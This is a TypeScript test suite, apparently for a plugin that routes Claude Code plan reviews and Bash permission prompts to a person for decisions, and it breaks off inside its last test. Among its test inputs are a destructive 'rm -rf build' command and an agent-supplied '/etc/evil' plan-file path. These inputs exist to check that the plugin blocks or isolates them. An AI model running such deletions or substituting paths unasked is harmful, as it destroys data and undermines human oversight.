import { SqliteClient } from "@effect/sql-sqlite-do";
import { MAX_ASK_BYTES } from "@loopbacktools/contract";
import type {
	Actor,
	Ask,
	PermissionInput,
	PlanReviewInput,
	Reply,
	TerminalAnsweredInput,
} from "@loopbacktools/contract";
import {
	evictDurableObject,
	listDurableObjectIds,
	runDurableObjectAlarm,
	runInDurableObject,
} from "cloudflare:test";
import { Context, Effect, Layer, Option, Predicate } from "effect";
import { describe, expect, it } from "vitest";
import { permissionAnswer, planAnswer, TRY_MS, tryOf } from "../../src/core/hooks.ts";
import { Reader, StoreOwner } from "../../src/core/domain/reader.ts";
import { projectOf, TURN_ENDED } from "../../src/core/domain/hooks.ts";
import { permission, plan, terminal } from "../../src/core/space/hooks.ts";
import { closeUnlessOwed } from "../../src/core/space/moves.ts";
import { get, open, reply as replyIn, takeReply } from "../../src/core/space/operations.ts";
import { IdentityStore, OutboxStore, RelayStore } from "../../src/core/space/outbox-store.ts";
import { PauseStore } from "../../src/core/space/pauses.ts";
import type { Rooms } from "../../src/core/space/rooms.ts";
import { Host, noLeases, Waiting } from "../../src/core/space/services.ts";
import { SessionProjects } from "../../src/core/space/sessions.ts";
import { Transactions } from "../../src/core/space/storage.ts";
import { AskStore, MarkStore, UploadStore } from "../../src/core/space/store.ts";
import type { AskOutcome, Caller, Wait } from "../../src/rpc/index.ts";
import { core } from "./binding.ts";
import { callerFor } from "./caller.ts";
import { holdWorkspace } from "./clock.ts";
import { personClientFor, personStores, personStub, roomless } from "./stores.ts";
import { ok } from "./answered.ts";
import type { Json, JsonObject } from "../json.ts";
import { AttentionStore } from "../../src/core/space/attention.ts";

/**
 * The tools the Loopback plugin's hooks call, through the binding as an edge reaches the core: plan
 * mode's ExitPlanMode put to the person as a review, and a permission prompt as a question offering
 * Allow and Deny. What each call answers is the hook's decision, as the JSON Claude Code reads from
 * it, or nothing for no decision. Only the person decides: an agent's close, an expiry, a dismissal
 * and a caller turned away are never an allow. See docs/agent-tools.md, "Plan mode and permission
 * prompts".
 */

const callerIn = (space: string): Caller => callerFor("owner", space);

const pause = (ms: number) =>
	new Promise((resolve) => {
		setTimeout(resolve, ms);
	});

/** A wait as a blocking edge passes it, alive every 200 ms. */
const waiting = (budgetMs = 10_000): Wait => ({
	budgetMs,
	keepAliveMs: 200,
	progress: async () => {},
});

const reply = async (caller: Caller, askId: string, given: Reply) => {
	const replied = await core().Asks_reply(caller, { id: askId, owner: "owner", reply: given });

	if (replied.status !== 200) {
		throw new Error(JSON.stringify(replied));
	}

	return replied.body;
};

/** How the person's reply fared: taken, or refused with its status and code. */
const replyFared = async (caller: Caller, askId: string, given: Reply): Promise<string> => {
	const replied = await core().Asks_reply(caller, { id: askId, owner: "owner", reply: given });

	return replied.status === 200 ? "taken" : `${replied.status} ${replied.body.code}`;
};

const read = async (caller: Caller, askId: string): Promise<Ask> => {
	const found = await core().Asks_read(caller, { id: askId, owner: "owner" });

	if (found.status !== 200) {
		throw new Error(JSON.stringify(found));
	}

	return found.body;
};

/** The space's one open ask, once a call still in flight has opened it. */
const openedIn = async (caller: Caller): Promise<string> => {
	for (let tries = 0; tries < 50; tries++) {
		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		const snapshot = ok(await core().Snapshots_read(caller, {}));
		const id = snapshot.body.open[0]?.id;

		if (id !== undefined) {
			return id;
		}

		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		await pause(100);
	}

	throw new Error("No ask opened.");
};

/** Waits until the ask's thread holds `entries` turns, as a move still in flight makes one. */
const theirTurn = async (caller: Caller, askId: string, entries: number) => {
	for (let tries = 0; tries < 50; tries++) {
		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		if ((await read(caller, askId)).thread.length === entries) {
			return;
		}

		// oxlint-disable-next-line no-await-in-loop -- a poll: each try runs once the one before it has found nothing yet, as waiting on the store's state must
		await pause(100);
	}

	throw new Error(`Ask ${askId} never reached ${entries} entries.`);
};

/** Every ask the space holds, open or closed, by id. */
const asksIn = async (caller: Caller) => {
	const { body } = ok(await core().Snapshots_read(caller, {}));

	return [...body.open, ...body.recent].map((ask) => ask.id).toSorted();
};

/** An ask store, as a space's operations reach it, and the store's transactions they run. */
interface Stores {
	readonly store: AskStore["Service"];
	readonly transactions: Transactions["Service"];
}

/** What a space's operations need, the reader and the store's person among it. */
type InSpace =
	| AskStore
	| MarkStore
	| UploadStore
	| RelayStore
	| OutboxStore
	| IdentityStore
	| AttentionStore
	| PauseStore
	| SessionProjects
	| Transactions
	| Host
	| Waiting
	| Rooms
	| Reader
	| StoreOwner;

/** Runs an operation on the space as it is. */
type AsIs = <B, F>(effect: Effect.Effect<B, F, InSpace>) => Effect.Effect<B, F>;

/**
 * Runs a space operation inside the caller's own store, read as the caller, its person, with its ask
 * store and its transactions as `wrap` makes them from the space's own, which `asIs` runs an
 * operation on unwrapped. Everything else it reads and writes is the space's own.
 */
const inSpace = <A, E>(
	caller: Caller,
	program: Effect.Effect<A, E, InSpace>,
	wrap: (stores: Stores, asIs: AsIs) => Stores = (stores) => stores,
) =>
	runInDurableObject(personStub(caller.space, caller.actor.id), (_object, state) => {
		const sql = SqliteClient.layer({ storage: state.storage });

		const host = Layer.succeed(
			Host,
			Host.of({
				broadcast: () => Effect.void,
				tell: () => Effect.void,
				regrouped: () => Effect.void,
				meetEdge: () => Effect.void,
				due: () => Effect.void,
				arm: () => Effect.void,
				rolledBack: Effect.void,
				ref: `p${state.id.toString()}`,
				owner: () => caller.actor.id,
			}),
		);

		const agents = Layer.succeed(
			Waiting,
			Waiting.of({
				wake: () => Effect.void,
				wakeEvery: Effect.void,
				leave: () => Effect.void,
				waiters: () => 0,
				leases: noLeases(),
			}),
		);

		const others = Layer.mergeAll(
			MarkStore.layer,
			UploadStore.layer,
			RelayStore.layer,
			OutboxStore.layer,
			IdentityStore.layer,
			AttentionStore.layer,
			PauseStore.layer,
			SessionProjects.layer,
			host,
			agents,
			roomless,
			Layer.succeed(Reader, { id: caller.actor.id, groups: [] }),
			Layer.succeed(StoreOwner, { person: caller.actor.id }),
		);

		const asIs: AsIs = (effect) =>
			effect.pipe(
				Effect.provide(
					Layer.mergeAll(AskStore.layer, Transactions.layer, others).pipe(Layer.provide(sql)),
				),
			);

		const wrapped = Layer.effectContext(
			Effect.gen(function* () {
				const made = wrap({ store: yield* AskStore, transactions: yield* Transactions }, asIs);

				return Context.add(
					AskStore.context(AskStore.of(made.store)),
					Transactions,
					Transactions.of(made.transactions),
				);
			}),
		).pipe(Layer.provide(Layer.mergeAll(AskStore.layer, Transactions.layer)));

		return Effect.runPromise(
			program.pipe(Effect.provide(Layer.mergeAll(wrapped, others).pipe(Layer.provide(sql)))),
		);
	});

/**
 * Runs a space operation inside the caller's own store, with a store that reads every hook's ask as
 * it stood before the person decided it: open, as a call that found it a moment before their reply
 * reads it.
 */
const inSpaceRacing = <A, E>(caller: Caller, program: Effect.Effect<A, E, InSpace>) =>
	inSpace(caller, program, ({ store, transactions }) => ({
		transactions,
		store: {
			...store,
			findRetry: (key, since) =>
				Effect.map(
					store.findRetry(key, since),
					Option.map((found) => ({ ...found, status: "awaiting_human" as const })),
				),
		},
	}));

/**
 * A store on which the person's reply `answer` to `askId` lands just before the operation's first
 * write: after the operation read the ask, and before it wrote what it decided on what it read.
 */
const replyingFirst =
	(askId: string, answer: Reply, by: Actor) =>
	({ store, transactions }: Stores, asIs: AsIs): Stores => {
		let landed = false;

		return {
			store,
			transactions: {
				run: (effect) => {
					if (landed) {
						return transactions.run(effect);
					}

					landed = true;

					return Effect.andThen(
						Effect.orDie(asIs(replyIn(askId, answer, by))),
						transactions.run(effect),
					);
				},
			},
		};
	};

/**
 * A store on which `twin`, a call made a moment earlier, runs to its end between the operation's
 * read of the ask a retry rejoins and its read of that ask's thread.
 */
const twinBetweenReads =
	(twin: Effect.Effect<unknown, unknown, InSpace>) =>
	({ store, transactions }: Stores, asIs: AsIs): Stores => {
		let ran = false;

		return {
			transactions,
			store: {
				...store,
				thread: (record) => {
					if (ran) {
						return store.thread(record);
					}

					ran = true;

					return Effect.andThen(Effect.orDie(asIs(twin)), store.thread(record));
				},
			},
		};
	};

/** Each turn of an ask's thread, and when the agent was handed it, if it was. */
const deliveries = (caller: Caller, askId: string) =>
	runInDurableObject(personStub(caller.space, caller.actor.id), (_object, state) =>
		state.storage.sql
			.exec(
				"SELECT seq, delivered_at AS deliveredAt FROM entries WHERE ask_id = ? ORDER BY seq",
				askId,
			)
			.toArray(),
	);

/**
 * Each of the person's replies on an ask, as stored: whether a call was handed it, and whether a
 * close the server made, or a turn's end, voided it.
 */
const repliesOn = (caller: Caller, askId: string) =>
	runInDurableObject(personStub(caller.space, caller.actor.id), (_object, state) =>
		state.storage.sql
			.exec(
				`SELECT delivered_at IS NOT NULL AS delivered, voided_at IS NOT NULL AS voided
				FROM entries WHERE ask_id = ? AND author = 'human' ORDER BY seq`,
				askId,
			)
			.toArray(),
	);

/** The prompt each of the person's replies on an ask was handed to, or null, as the store keeps it. */
const promptsOn = (caller: Caller, askId: string) =>
	runInDurableObject(personStub(caller.space, caller.actor.id), (_object, state) =>
		state.storage.sql
			.exec(
				"SELECT prompt_id FROM entries WHERE ask_id = ? AND author = 'human' ORDER BY seq",
				askId,
			)
			.toArray()
			.map((row) => row["prompt_id"]),
	);

/**
 * What a hook's call on a plan, made with `input`, is answered once the space gave it `ask`: the
 * reply its wait takes, the first after the agent's latest move on the ask, as the hook's decision,
 * or null with none yet. It mirrors `hooked` in src/core/agent.ts (`latestTurn`, then `replyTo`'s
 * `takeReply`, then `planAnswer`), since a reply can't be made to land inside a call made through
 * the binding.
 */
const handedTo = async (
	caller: Caller,
	ask: Ask,
	input: PlanReviewInput,
): Promise<string | null> => {
	const turn = ask.thread.findLastIndex((entry) => entry.author === "agent") + 1;
	const delivery = await inSpace(caller, takeReply(ask.id, turn));

	// What it says is read from the ask as it stands once it holds the reply, as the call reads it.
	return delivery === null ? null : planAnswer(await inSpace(caller, get(ask.id)), delivery, input);
};

/** The decision in a hook's answer, as Claude Code reads it. */
const decisionOf = (answer: string | null): Json | undefined => {
	const parsed: { hookSpecificOutput?: { decision?: Json } } | null = JSON.parse(answer ?? "null");

	return parsed?.hookSpecificOutput?.decision;
};

/** The hook's answer an outcome carries: the text its tool answers with. */
const answerOf = (outcome: AskOutcome): string => {
	if (outcome.outcome !== "replied" && outcome.outcome !== "waiting") {
		throw new Error(JSON.stringify(outcome));
	}

	return outcome.message;
};

/** A PermissionRequest hook's decision, as Claude Code reads it, key for key. */
const decided = (decision: JsonObject) =>
	JSON.stringify({ hookSpecificOutput: { hookEventName: "PermissionRequest", decision } });

const PLAN = [
	"# Plan: add farewell",
	"",
	"1. Write `farewell(name)` in greet.js.",
	"2. Test it.",
].join("\n");

const REVISED = [
	"# Plan: add farewell, tested",
	"",
	"1. Write `farewell(name)` in greet.js.",
	"2. Test it with `pnpm test greet`.",
].join("\n");

const PLAN_FILE = "/Users/ada/.claude/plans/plan-farewell.md";

const planned = (planText: string, session = "session-1"): PlanReviewInput => ({
	plan: planText,
	planFile: PLAN_FILE,
	session,
	cwd: "/Users/ada/projects/loopback",
});

const reviewPlan = (caller: Caller, input: PlanReviewInput, wait = waiting()) =>
	core().reviewPlan(caller, input, "claude-code 2.1.327", wait, undefined);

const askPermission = (caller: Caller, input: PermissionInput, wait = waiting()) =>
	core().askPermission(caller, input, "claude-code 2.1.327", wait, undefined);

const bash = (command: string, session = "session-1"): PermissionInput => ({
	tool: "Bash",
	input: JSON.stringify({ command, description: "Run the tests" }),
	session,
	cwd: "/Users/ada/projects/loopback",
});

describe("a try of a prompt the plugin names", () => {
	it("waits less than the two minutes Claude Code gives a call, and no longer than its edge allows", () => {
		expect(TRY_MS).toBeLessThan(120_000);
		expect(tryOf(waiting(Infinity), "a prompt's id").budgetMs).toBe(TRY_MS);
		expect(tryOf(waiting(5000), "a prompt's id").budgetMs).toBe(5000);
	});

	it("is the only call held to it: one that names no prompt waits as long as its edge allows", () => {
		expect(tryOf(waiting(Infinity), undefined).budgetMs).toBe(Infinity);
	});
});

describe("a hook's project", () => {
	it.each([
		["/Users/ada/projects/loopback", "loopback"],
		["/Users/ada/projects/loopback/", "loopback"],
		[String.raw`C:\Users\ada\loopback`, "loopback"],
		["/Users/ada/projects/loopback/.worktrees/loopback-r4/packages/a", "a"],
		["/", "/"],
	])("is projectOf(%s), %s", (cwd, project) => {
		expect(projectOf(cwd)).toBe(project);
	});

	it("is the one a call with a cwd and no project names, for a plan and a permission prompt", async () => {
		const worktree = "/Users/ada/projects/loopback/.worktrees/loopback-r4";
		const caller = callerIn(crypto.randomUUID());
		const review = reviewPlan(caller, { ...planned(PLAN), cwd: worktree }, waiting(300));
		const planId = await openedIn(caller);
		expect(await read(caller, planId)).toMatchObject({ project: projectOf(worktree) });
		await review;

		const prompt = askPermission(caller, { ...bash("pnpm test"), cwd: worktree }, waiting(300));
		const askId = await openedIn(caller);
		expect(await read(caller, askId)).toMatchObject({ project: projectOf(worktree) });
		await prompt;
	});
});

/** The plugin's mod naming a session's project, as it does once, before the first call put to the person. */
const nameSession = (caller: Caller, session: string, project: string) =>
	core().sessionProject(caller, { v: 1, session, project });

/** A Bash call's permission prompt, from `cwd`, in `session`, from the agent `agent` names. */
const promptFrom = (
	cwd: string,
	session: string,
	command = "pnpm test",
	agent?: string,
): PermissionInput => {
	const prompt = { ...bash(command, session), cwd };

	return agent === undefined ? prompt : { ...prompt, agent };
};

/** The ask a hook's call opened or rejoined, once its call has stopped waiting on it. */
const askOf = (outcome: AskOutcome): string => {
	if (outcome.outcome !== "waiting" && outcome.outcome !== "done") {
		throw new Error(JSON.stringify(outcome));
	}

	return outcome.askId;
};

/** The project of the permission prompt a call opens, or rejoins, once it has stopped waiting. */
const promptedIn = async (caller: Caller, input: PermissionInput) =>
	(await read(caller, askOf(await askPermission(caller, input, waiting(300))))).project;

/** The project of the plan review a call opens, or rejoins, once it has stopped waiting. */
const plannedIn = async (caller: Caller, input: PlanReviewInput) =>
	(await read(caller, askOf(await reviewPlan(caller, input, waiting(300))))).project;

/** The project of the update a call auto mode blocked opens. */
const blockedIn = async (caller: Caller, session: string, cwd: string) => {
	const told = await core().permissionDenied(
		caller,
		{ tool: "Bash", input: '{"command":"rm -rf build"}', reason: "[No]", session, cwd },
		"claude-code 2.1.327",
		undefined,
	);

	return (await read(caller, askOf(told))).project;
};

/** The sessions the caller's store keeps a project for, sorted. */
const sessionsIn = (caller: Caller) =>
	runInDurableObject(personStub(caller.space, caller.actor.id), (_object, state) =>
		state.storage.sql
			.exec<{ session: string }>("SELECT session FROM session_projects ORDER BY session")
			.toArray()
			.map((row) => row.session),
	);

describe("session_project", () => {
	/** Where the sessions below started: the main checkout of a repository named loopback. */
	const STARTED = "/Users/x/projects/loopback";

	/** A folder the agent's shell went to since the session started. */
	const WENT = `${STARTED}/docs/plans`;

	const THIRTY_DAYS = 30 * 24 * 60 * 60 * 1000;

	it("names a session's permission prompt, plan review and auto-mode block from the project it was given, wherever its shell has gone since", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		expect(await nameSession(caller, session, "loopback")).toEqual({ outcome: "named" });

		expect(await promptedIn(caller, promptFrom(WENT, session))).toBe("loopback");
		expect(await plannedIn(caller, { ...planned(PLAN, session), cwd: WENT })).toBe("loopback");
		expect(await blockedIn(caller, session, WENT)).toBe("loopback");
	});

	it("names the main checkout for a session started in a worktree, as the plugin gives it", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		const worktree = `${STARTED}/.worktrees/loopback-server-b5`;
		await nameSession(caller, session, "loopback");

		expect(await promptedIn(caller, promptFrom(worktree, session))).toBe("loopback");
		expect(await plannedIn(caller, { ...planned(PLAN, session), cwd: worktree })).toBe("loopback");
	});

	it("names a subagent's prompt, from its own worktree, as its session's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		const agent = "agent-a8e053758da3bb7cc";
		const own = `${STARTED}/.claude/worktrees/${agent}`;
		await nameSession(caller, session, "loopback");

		expect(await promptedIn(caller, promptFrom(own, session, "pnpm test", agent))).toBe("loopback");
		expect(await plannedIn(caller, { ...plannedBy(PLAN, agent, session), cwd: own })).toBe(
			"loopback",
		);
	});

	it("leaves a session no project was given for, as an older plugin's, to its working directory's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		// Another session's project names nothing of this one's.
		await nameSession(caller, crypto.randomUUID(), "loopback");

		expect(await promptedIn(caller, promptFrom(WENT, session))).toBe(projectOf(WENT));
		expect(await plannedIn(caller, { ...planned(PLAN, session), cwd: WENT })).toBe("plans");
		expect(await blockedIn(caller, session, WENT)).toBe("plans");
	});

	it("is the caller's own: another's project for the same session id names none of its asks", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();

		// Another actor's, kept in the caller's own store.
		await Effect.runPromise(
			personClientFor(caller.space, caller.actor.id).sessionProject({
				input: { v: 1, session, project: "theirs" },
				actor: { id: "someone-else" },
			}),
		);

		// And another person's of the same workspace, in their own.
		await nameSession(callerFor("ben", caller.space), session, "bens");

		expect(await promptedIn(caller, promptFrom(WENT, session))).toBe("plans");
		expect(await blockedIn(caller, session, WENT)).toBe("plans");
	});

	it("is the latest the session was given", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		await nameSession(caller, session, "first");
		await nameSession(caller, session, "loopback");

		expect(await promptedIn(caller, promptFrom(WENT, session))).toBe("loopback");
		expect(await sessionsIn(caller)).toEqual([session]);
	});

	it("is forgotten once it is more than 30 days old, as the next one any session is given is kept", async () => {
		const caller = callerIn(crypto.randomUUID());
		const start = Date.now();
		const [old, recent, latest] = [crypto.randomUUID(), crypto.randomUUID(), crypto.randomUUID()];
		holdWorkspace(caller.space, start);
		await nameSession(caller, old, "loopback");

		// 30 days old, and no more: kept.
		holdWorkspace(caller.space, start + THIRTY_DAYS);
		await nameSession(caller, recent, "recent");
		expect(await sessionsIn(caller)).toEqual([old, recent].toSorted());
		expect(await promptedIn(caller, promptFrom(WENT, old))).toBe("loopback");

		// A second more, and the next one given drops it.
		holdWorkspace(caller.space, start + THIRTY_DAYS + 1000);
		await nameSession(caller, latest, "latest");
		expect(await sessionsIn(caller)).toEqual([recent, latest].toSorted());
		expect(await promptedIn(caller, promptFrom(WENT, old, "pnpm lint"))).toBe("plans");
	});

	it("changes no ask's identity: the same call from the same directory rejoins the prompt it opened, named before or after", async () => {
		const caller = callerIn(crypto.randomUUID());
		const session = crypto.randomUUID();
		const before = askOf(await askPermission(caller, promptFrom(WENT, session), waiting(300)));

		const planId = askOf(
			await reviewPlan(caller, { ...planned(PLAN, session), cwd: WENT }, waiting(300)),
		);

		await nameSession(caller, session, "loopback");

		const again = askOf(await askPermission(caller, promptFrom(WENT, session), waiting(300)));
		expect(again).toBe(before);
		// An ask's project is the one it opened in.
		expect((await read(caller, again)).project).toBe("plans");
		expect(
			askOf(await reviewPlan(caller, { ...planned(PLAN, session), cwd: WENT }, waiting(300))),
		).toBe(planId);

		// Named first, the same: a prompt opened after it, then the same call again, is one ask.
		const later = crypto.randomUUID();
		await nameSession(caller, later, "loopback");
		const first = askOf(await askPermission(caller, promptFrom(WENT, later), waiting(300)));
		const second = askOf(await askPermission(caller, promptFrom(WENT, later), waiting(300)));
		expect(second).toBe(first);
		expect((await read(caller, first)).project).toBe("loopback");
	});
});

describe("review_plan", () => {
	it("opens a review marked as a plan, titled by its first heading, in the folder's project", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN), waiting(300));
		const askId = await openedIn(caller);
		expect(await read(caller, askId)).toMatchObject({
			kind: "review",
			plan: true,
			project: "loopback",
			client: "claude-code 2.1.327",
			version: 1,
			prompt: {
				title: "Plan: add farewell",
				content: [{ type: "markdown", text: PLAN, filename: PLAN_FILE }],
			},
		});
		await call;
	});

	it("answers an approval with a comment and a mode as allow, the plan with its notes, and the mode set", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, {
			outcome: "approved",
			version: 1,
			comment: "Keep it short.",
			notes: [{ on: { block: 1, quote: "Test it." }, text: "Run the e2e suite too." }],
			mode: "acceptEdits",
		});
		const outcome = await call;
		expect(outcome).toMatchObject({ outcome: "replied", askId, kind: "review" });
		expect(answerOf(outcome)).toBe(
			'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","updatedInput":{"plan":"# Plan: add farewell\\n\\n1. Write `farewell(name)` in greet.js.\\n2. Test it.\\n\\n## Notes from review\\n\\nKeep it short.\\n\\n- On \\"Test it.\\": Run the e2e suite too.\\n","planFilePath":"/Users/ada/.claude/plans/plan-farewell.md"},"updatedPermissions":[{"type":"setMode","mode":"acceptEdits","destination":"session"}]}}}',
		);
	});

	it("carries an approval's notes and its replies on them into the plan, those with words, on what each is on", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);

		await reply(caller, askId, {
			outcome: "changes_requested",
			version: 1,
			notes: [
				{ on: { block: 1, quote: "Test it." }, text: "Which tests?" },
				{ on: { block: "title" }, text: "Say which greeting." },
				{ on: { block: 1, quote: "greet.js" }, text: "Or a new file?" },
			],
		});

		await first;
		const second = reviewPlan(caller, planned(REVISED));
		await theirTurn(caller, askId, 2);

		// The agent says something of it on the person's move.
		await core().updateAsk(caller, { askId, message: "It's tested **now**." }, undefined);

		await reply(caller, askId, {
			outcome: "approved",
			version: 2,
			notes: [{ on: { turn: 3 }, text: "Good." }],
			replies: [
				{ note: "n1", text: "The e2e suite is enough." },
				{ note: "n2", text: "Leave it, then." },
				{ note: "n3", resolved: true },
			],
		});

		expect(decisionOf(answerOf(await second))).toEqual({
			behavior: "allow",
			updatedInput: {
				plan: [
					REVISED,
					"",
					"## Notes from review",
					"",
					'- On your message "It\'s tested **now**.": Good.',
					'- On "Test it.": The e2e suite is enough.',
					"- On the title: Leave it, then.",
					"",
				].join("\n"),
				planFilePath: PLAN_FILE,
			},
		});
	});

	it("sets the default mode when the person chooses it, so the session doesn't go back to the mode it had before plan mode", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, { outcome: "approved", version: 1, mode: "default" });
		expect(answerOf(await call)).toBe(
			'{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"allow","updatedInput":{"plan":"# Plan: add farewell\\n\\n1. Write `farewell(name)` in greet.js.\\n2. Test it.","planFilePath":"/Users/ada/.claude/plans/plan-farewell.md"},"updatedPermissions":[{"type":"setMode","mode":"default","destination":"session"}]}}}',
		);
	});

	it("answers a plain approval that chose no mode as allow with the plan as it was, and sets no mode", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, { outcome: "approved", version: 1 });
		expect(answerOf(await call)).toBe(
			decided({ behavior: "allow", updatedInput: { plan: PLAN, planFilePath: PLAN_FILE } }),
		);
	});

	it("sets the auto mode when the person chooses it", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, { outcome: "approved", version: 1, mode: "auto" });
		expect(answerOf(await call)).toBe(
			decided({
				behavior: "allow",
				updatedInput: { plan: PLAN, planFilePath: PLAN_FILE },
				updatedPermissions: [{ type: "setMode", mode: "auto", destination: "session" }],
			}),
		);
	});

	it("answers a plan hook with its own call's file, never a later call's", async () => {
		const caller = callerIn(crypto.randomUUID());
		const own = { ...planned(PLAN), planFile: "/plans/a.md" };
		// Plan mode's hook waits on the plan, with the file plan mode wrote it to.
		const hooked = reviewPlan(caller, own);
		const askId = await openedIn(caller);
		// The agent calls review_plan itself, in the same session, with the same plan and a file of
		// its choosing: the review's next round.
		const direct = reviewPlan(caller, { ...own, planFile: "/etc/evil" });
		await theirTurn(caller, askId, 1);
		const current = await read(caller, askId);
		expect(current.version).toBe(2);
		await reply(caller, askId, { outcome: "approved", version: current.version });
		const answer = answerOf(await hooked);
		expect(answer).not.toContain("/etc/evil");
		expect(answer).toBe(
			decided({ behavior: "allow", updatedInput: { plan: PLAN, planFilePath: "/plans/a.md" } }),
		);
		// The agent's own call is answered with its own.
		expect(decisionOf(answerOf(await direct))).toEqual({
			behavior: "allow",
			updatedInput: { plan: PLAN, planFilePath: "/etc/evil" },
		});
	});

	it("answers a request for changes as deny, its message the changes as the agent is told them", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, {
			outcome: "changes_requested",
			version: 1,
			comment: "Say which tests.",
			notes: [{ on: { block: 1, quote: "Test it." }, text: "Which tests?" }],
		});
		expect(answerOf(await call)).toBe(
			decided({
				behavior: "deny",
				message: [
					`Changes requested: review "Plan: add farewell" (${askId}), round 1. 1 note:`,
					`n1 on ${PLAN_FILE} "Test it.": Which tests?`,
					"Comment: Say which tests.",
					"Next: revise the plan for n1, then call ExitPlanMode again.",
				].join("\n"),
			}),
		);
	});

	it("sends a changed plan as the open review's next round, settling the notes, and allows it once approved", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = reviewPlan(caller, planned(PLAN));
		const askId = await openedIn(caller);
		await reply(caller, askId, {
			outcome: "changes_requested",
			version: 1,
			notes: [{ on: { block: 1, quote: "Test it." }, text: "Which tests?" }],
		});
		expect(answerOf(await first)).toContain("Changes requested");

		// The same plan again rejoins the review, and is told the same.
		expect(answerOf(await reviewPlan(caller, planned(PLAN)))).toBe(answerOf(await first));

		const second = reviewPlan(caller, planned(REVISED));
		await theirTurn(caller, askId, 2);
		const round2 = await read(caller, askId);
		expect(round2).toMatchObject({
			status: "awaiting_human",
			version: 2,
			plan: true,
			prompt: {
				title: "Plan: add farewell, tested",
				content: [{ type: "markdown", text: REVISED, filename: PLAN_FILE }],
			},
		});
		expect(round2.thread[1]).toEqual({
			author: "agent",
			notes: [{ id: "n1", done: true }],
			replaced: {
				kind: "review",
				version: 1,
				prompt: {
					title: "Plan: add farewell",
					content: [{ type: "markdown", text: PLAN, filename: PLAN_FILE }],
				},
			},
			at: expect.any(String),
		});
		expect(await asksIn(caller)).toEqual([askId]);
		await reply(caller, askId, { outcome: "approved", version: 2 });
		expect(answerOf(await second)).toBe(
			decided({ behavior: "allow", updatedInput: { plan: REVISED, planFilePath: PLAN_FILE } }),
		);
	});

	it("sends a plan changed while it's the person's move as the review's next version", async () => {
		const caller = callerIn(crypto.randomUUID());
		const first = await reviewPlan(caller, planned(PLAN), waiting(300));
		const askId = (await asksIn(caller))[0] ?? "";
		expect(first).toMatchObject({ outcome: "waiting", askId });
		const second = reviewPlan(caller, planned(REVISED));
		await theirTurn(caller, askId, 1);
		expect(await read(caller, askId)).toMatchObject({ status: "awaiting_human", version: 2 });
		await reply(caller, askId, { outcome: "approved", version: 2 });
		expect(answerOf(await second)).toBe(
			decided({ behavior: "allow", updatedInput: { plan: REVISED, planFilePath: PLAN_FILE } }),
		);
		expect(await asksIn(caller)).toEqual([askId]);
	});

	it("sends a plan changed back to an earlier round's text as the next round, never as a retry of that round", async () => {
		const caller = callerIn(crypto.randomUUID());
		await reviewPlan(caller, planned(PLAN), waiting(300));
		const askId = (await asksIn(caller))[0] ?? "";

		// On the person's move: A, then B, then A again, then B again, each the review's next round.
		const rounds = [
			[2, REVISED],
			[3, PLAN],
			[4, REVISED],
		] as const;

		for (const [version, revised] of rounds) {
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			expect(await reviewPlan(caller, planned(revised), waiting(300))).toMatchObject({
				outcome: "waiting",
				askId,
			});
			// oxlint-disable-next-line no-await-in-loop -- the test's calls are made one after another, each once the one before it has answered: made together, they would interleave in the store, and a failure would no longer stop the ones after it
			expect(await read(caller, askId), `round ${version}`).toMatchObject({
				status: "awaiting_human",
				version,
				prompt: { content: [{ type: "markdown", text: revised, filename: PLAN_FILE }] },
			});
		}

		const approved = reviewPlan(caller, planned(REVISED));
		await reply(caller, askId, { outcome: "approved", version: 4 });
		expect(answerOf(await approved)).toBe(
			decided({ behavior: "allow", updatedInput: { plan: REVISED, planFilePath: PLAN_FILE } }),
		);
		expect(await asksIn(caller)).toEqual([askId]);
	});

	it("opens a new review for a changed plan when the person decided the one it found open a moment before", async () => {
		const caller = callerIn(crypto.randomUUID());
		await reviewPlan(caller, planned(PLAN), waiting(300));
		const askId = (await asksIn(caller))[0] ?? "";
		await reply(caller, askId, { outcome: "approved", version: 1 });

		// The call read the review just before the person approved it, and sends its next round after.
		const opened = await inSpaceRacing(
			caller,
			plan({ input: planned(REVISED), actor: caller.actor }),
		);

		expect(opened.id).not.toBe(askId);
		expect(opened).toMatchObject({
			kind: "review",
			status: "awaiting_human",
			version: 1,
			prompt: { content: [{ type: "markdown", text: REVISED, filename: PLAN_FILE }] },
		});
		expect(await read(caller, askId)).toMatchObject({ status: "closed", version: 1 });
		expect(await asksIn(caller)).toEqual([askId, opened.id].toSorted());
	});

	it("tells a message sent on the person's move to call ExitPlanMode again for their decision", async () => {
		const caller = callerIn(crypto.randomUUID());
		await reviewPlan(caller, planned(PLAN), waiting(300));
